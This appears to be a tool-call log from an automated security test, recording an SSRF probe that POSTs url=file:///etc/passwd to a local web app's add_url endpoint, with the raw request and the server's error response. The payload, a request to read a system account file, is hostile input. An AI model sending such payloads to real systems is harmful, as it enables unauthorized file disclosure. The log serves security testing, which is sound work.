# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: ssrf_file_passwd
- **Call ID**: 3JWlz7agwQF3VaEVHOGmYgSKHwT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=file:///etc/passwd
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/add_url
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/add_url)
[info] request packet (278 bytes):
POST /add_url HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 32
Content-Type: application/x-www-form-urlencoded

url=file%3A%2F%2F%2Fetc%2Fpasswd
[info] remote 127.0.0.1:5003 is open
[info] dns: 165ns, connect: 448.735µs, server: 34.43023ms, total: 46.139299ms
[info] response: HTTP/1.1 200 OK (body size: 61)
[info] request packet [size:278] saved to /home/djx/yakit-projects/temp/http-request-1954695606.txt
[info] response packet [size:226] saved to /home/djx/yakit-projects/temp/http-response-2166185955.txt
[info] response packet (226 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 02:29:24 GMT
Content-Type: application/json
Connection: close
Content-Length: 61

{
  "message": "Error in saving URL..",
  "success": false
}

``````````

## STDERR

(empty)
